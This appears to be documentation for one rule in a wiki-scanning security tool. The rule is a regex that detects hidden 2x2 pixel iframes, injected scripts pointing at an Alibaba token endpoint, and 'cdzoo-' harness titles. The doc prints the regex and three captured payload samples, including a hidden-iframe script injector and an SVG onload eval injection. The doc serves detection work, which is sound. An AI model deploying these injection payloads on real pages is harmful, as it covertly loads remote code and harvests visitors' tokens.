# `SIG_DOM_MUTATION_SCRIPT_INJECTION` — Dynamic Script & Hidden 2x2 Iframe Token Exfil Injection

| Field | Value |
| :--- | :--- |
| **Rule ID** | `SIG_DOM_MUTATION_SCRIPT_INJECTION` |
| **Name** | Dynamic Script & Hidden 2x2 Iframe Token Exfil Injection |
| **Wiki Tier** | `Tier D: Secondary Carrier Evasion & Exfiltration` |
| **Family** | `CARRIER_EVASION` (Tier D) |
| **Technique Lane** | `browser` |
| **Severity** | `high` |
| **Base Confidence** | `0.88` |
| **Population Attribution** | `carrier_exfil` — `max()` rollup in [`classifier.py`](../../src/sentinal_wiki_spider/forensics/classifier.py#L162-L164) assigns `0.88` to `carrier_exfil_score` |
| **Matcher Type** | Compiled Regular Expression (`pattern`, `re.IGNORECASE`) |
| **Implementation** | [`signatures.py`](../../src/sentinal_wiki_spider/forensics/signatures.py#L809-L822) |
| **Test Coverage** | [`test_sentinal_wiki_spider.py`](../../tests/test_sentinal_wiki_spider.py#L1899) |

---

## 1. Executive Summary & Threat Context

`SIG_DOM_MUTATION_SCRIPT_INJECTION` detects dynamic `<script>` injection pointing to Alibaba's Web UMID endpoint (`sg-wum.alibaba.com/w/wu.json`), hidden `width:2px;height:2px` micro-iframes used to execute cross-origin Baxia-signed subdocument fetches, and `cdzoo-<digits>` harness titles ([`payloads.jsonl`](../../sources/tencent-fleet-data/data/payloads.jsonl#L4), [`webhook-configurations.jsonl`](../../sources/tencent-fleet-data/data/webhook-configurations.jsonl)).

---

## 2. Technical Detection Logic (`SentinalWikiSpider` Implementation)

### 2.1 Rule Definition & Regex Pattern

```python
# src/sentinal_wiki_spider/forensics/signatures.py (lines 809-822)
    SignatureRule(
        rule_id="SIG_DOM_MUTATION_SCRIPT_INJECTION",
        name="Dynamic Script & Hidden 2x2 Iframe Token Exfil Injection",
        family="CARRIER_EVASION",
        technique_lane="browser",
        severity="high",
        base_confidence=0.88,
        wiki_tier="Tier D: Secondary Carrier Evasion & Exfiltration",
        description="Dynamically injects sg-wum.alibaba.com/w/wu.json scripts and 2x2px iframes to harvest tokens during page load.",
        pattern=re.compile(
            r"(?:sg-wum\.alibaba\.com/w/wu\.json|width:2px;height:2px|cdzoo-\d+)",
            re.IGNORECASE,
        ),
    ),
```

### 2.2 Downstream Pipeline Integration
- **Pass 1 Discovery ([`wiki_fingerprinter.py`](../../src/sentinal_wiki_spider/spider/wiki_fingerprinter.py#L436-L455))**: Layer 3 of `fingerprint_wiki_response()` runs `evaluate_signatures()` on candidate wiki page text (`snippet[:65536]`) and shallowly decoded payloads (`decode_recursive_payloads(..., max_b64_depth=2, max_unquote_depth=2)`).
- **Pass 2 Revision Forensics ([`pass2_orchestrator.py`](../../src/sentinal_wiki_spider/crawler/pass2_orchestrator.py#L539-L563))**: Evaluates all 38 rules against both the isolated net-new revision diff (`extract_post_from_revision()`) and every recursively decoded payload (`max_base64_depth=6`, `max_url_unquote_depth=5`, zero headless browser instrumentation hooks), rolling hits up into `WikiTarget.ai_verdict` ([`repositories.py`](../../src/sentinal_wiki_spider/db/repositories.py#L908)) and SARIF/JSONL/CSV/HTML exports ([`exporter.py`](../../src/sentinal_wiki_spider/forensics/exporter.py#L151-L816)).
- **Live Payload Inspector & Matrix ([`routes.py`](../../src/sentinal_wiki_spider/api/routes.py#L755-L868), [`repositories.py`](../../src/sentinal_wiki_spider/db/repositories.py#L1089-L1210))**: Exposed via `GET /api/rules`, `POST /api/inspect-payload`, and `sentinal-wiki-spider rules`.

---

## 3. Empirical Provenance & Verbatim Examples from `sources/`

Grounded in [`payloads.jsonl`](../../sources/tencent-fleet-data/data/payloads.jsonl) (`L4`, `L148`, `L164`), [`reports.jsonl`](../../sources/tencent-fleet-data/data/reports.jsonl), and [`webhook-configurations.jsonl`](../../sources/tencent-fleet-data/data/webhook-configurations.jsonl).

### Example 1: `width:2px;height:2px` Iframe + `sg-wum.alibaba.com/w/wu.json` (`payloads.jsonl` Line 148)
- **Source File**: [`payloads.jsonl#L148`](../../sources/tencent-fleet-data/data/payloads.jsonl#L148) (`payload-2cc3cd363f4be511471b`)
- **Input Snippet (`text`)**:
  ```javascript
  var f=document.createElement('iframe');f.style.cssText='width:2px;height:2px';f.src=u;document.body.appendChild(f);
  var q=document.createElement('script');q.src='https://sg-wum.alibaba.com/w/wu.json?bx-ua=fast-load&r='+Date.now();
  ```
- **`FindingMatch` Output** (`evaluate_signatures()`):
  - `confidence_score`: `0.88`
  - `severity`: `high` | `technique_lane`: `browser`
  - `matched_snippet`: `"var f=document.createElement('iframe');f.style.cssText='width:2px;height:2px';f.src=u;document.body.appendChild(f);\nvar q=document.createElement('script');q.src='https://sg-wum.alibaba.com/w/wu.js"`
  - `evidence_metadata`:
    ```json
    {
      "wiki_tier": "Tier D: Secondary Carrier Evasion & Exfiltration",
      "matched_token": "width:2px;height:2px"
    }
    ```

### Example 2: `<svg onload=eval(decodeURIComponent(...))>` Injection (`payloads.jsonl` Line 164)
- **Source File**: [`payloads.jsonl#L164`](../../sources/tencent-fleet-data/data/payloads.jsonl#L164) (`payload-329ddf7199d4cab15c0a`)
- **Input Snippet (`text`)**:
  ```html
  <svg onload=eval(decodeURIComponent('q.src=\'https://sg-wum.alibaba.com/w/wu.json?bx-ua=fast-load\';document.body.append(q);'))>
  ```
- **`FindingMatch` Output** (`evaluate_signatures()`):
  - `confidence_score`: `0.88`
  - `severity`: `high` | `technique_lane`: `browser`
  - `matched_snippet`: `"<svg onload=eval(decodeURIComponent('q.src=\\'https://sg-wum.alibaba.com/w/wu.json?bx-ua=fast-load\\';document.body.append(q);'))>"`
  - `evidence_metadata`:
    ```json
    {
      "wiki_tier": "Tier D: Secondary Carrier Evasion & Exfiltration",
      "matched_token": "sg-wum.alibaba.com/w/wu.json"
    }
    ```

### Example 3: Hyphenated `cdzoo-1791126451911` Carrier Title (`payloads.jsonl` Line 4)
- **Source File**: [`payloads.jsonl#L4`](../../sources/tencent-fleet-data/data/payloads.jsonl#L4) (`payload-00bd2a36382692287765`)
- **Input Snippet (`text`)**:
  ```html
  <!doctype html><meta charset=utf-8><title>cdzoo-1791126451911</title><body><h1 id=o>load</h1>
  ```
- **`FindingMatch` Output** (`evaluate_signatures()`):
  - `confidence_score`: `0.88`
  - `severity`: `high` | `technique_lane`: `browser`
  - `matched_snippet`: `"<!doctype html><meta charset=utf-8><title>cdzoo-1791126451911</title><body><h1 id=o>load</h1>"`
  - `evidence_metadata`:
    ```json
    {
      "wiki_tier": "Tier D: Secondary Carrier Evasion & Exfiltration",
      "matched_token": "cdzoo-1791126451911"
    }
    ```

---

## 4. Evasion, Edge Cases & False-Positive Safeguards

1. **Hyphenated `cdzoo-\d+` & Compact CSS `width:2px;height:2px`**: Matches exact hyphenated `cdzoo-` titles (`cdzoo-1791126451911`) and exact unspaced `width:2px;height:2px` micro-iframe styles; variants omitting the hyphen (`cdzoo1791...`) are still caught in the same harness by `sg-wum.alibaba.com/w/wu.json` and `width:2px;height:2px`.
2. **Multi-Rule Co-Triggering**: Fires alongside [`SIG_BAXIA_TOKEN_INTERCEPTOR`](./SIG_BAXIA_TOKEN_INTERCEPTOR.md), [`SIG_XHR_FETCH_MONKEYPATCH`](./SIG_XHR_FETCH_MONKEYPATCH.md), and [`SIG_SEND_BEACON_NO_CORS_LEAK`](./SIG_SEND_BEACON_NO_CORS_LEAK.md).
